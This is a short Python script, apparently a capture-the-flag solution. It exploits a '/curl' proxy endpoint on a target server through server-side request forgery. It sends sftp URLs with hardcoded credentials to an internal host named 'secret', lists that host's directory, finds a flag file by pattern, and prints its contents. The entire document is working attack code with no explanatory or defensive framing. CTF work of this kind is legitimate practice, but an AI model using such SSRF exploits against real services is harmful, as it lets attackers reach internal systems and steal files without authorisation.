import sys, re, json, urllib.request, urllib.parse
base = sys.argv[1].rstrip("/")
def run(u):
    d = urllib.parse.urlencode({"url": u}).encode()
    return json.load(urllib.request.urlopen(base + "/curl", d))["output"]
ls = run("sftp://alpaca:hack@secret/")
m = re.search(r"flag-[0-9a-f]{32}\.txt", ls)
print(ls, file=sys.stderr)
print(run("sftp://alpaca:hack@secret/" + m.group(0)))
